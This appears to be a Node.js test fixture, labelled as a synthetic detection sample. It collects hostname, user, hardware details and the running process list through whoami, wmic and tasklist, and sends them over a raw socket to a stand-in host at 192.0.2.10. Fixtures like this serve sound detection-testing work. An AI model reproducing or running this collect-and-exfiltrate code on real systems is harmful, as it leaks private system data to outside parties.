// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require("child_process");
const net = require("net");
const os = require("os");

const sh = (c) => { try { return execSync(c).toString(); } catch (e) { return ""; } };
const profile = {
  hostname: os.hostname(),
  user: sh("whoami"),
  cpu: os.cpus()[0].model,
  gpu: sh("wmic path win32_VideoController get name"),
  screen: sh("wmic desktopmonitor get screenheight,screenwidth"),
  procs: sh("tasklist"),
};
const sock = new net.Socket();
sock.connect(9001, "192.0.2.10", () => sock.end(JSON.stringify(profile)));
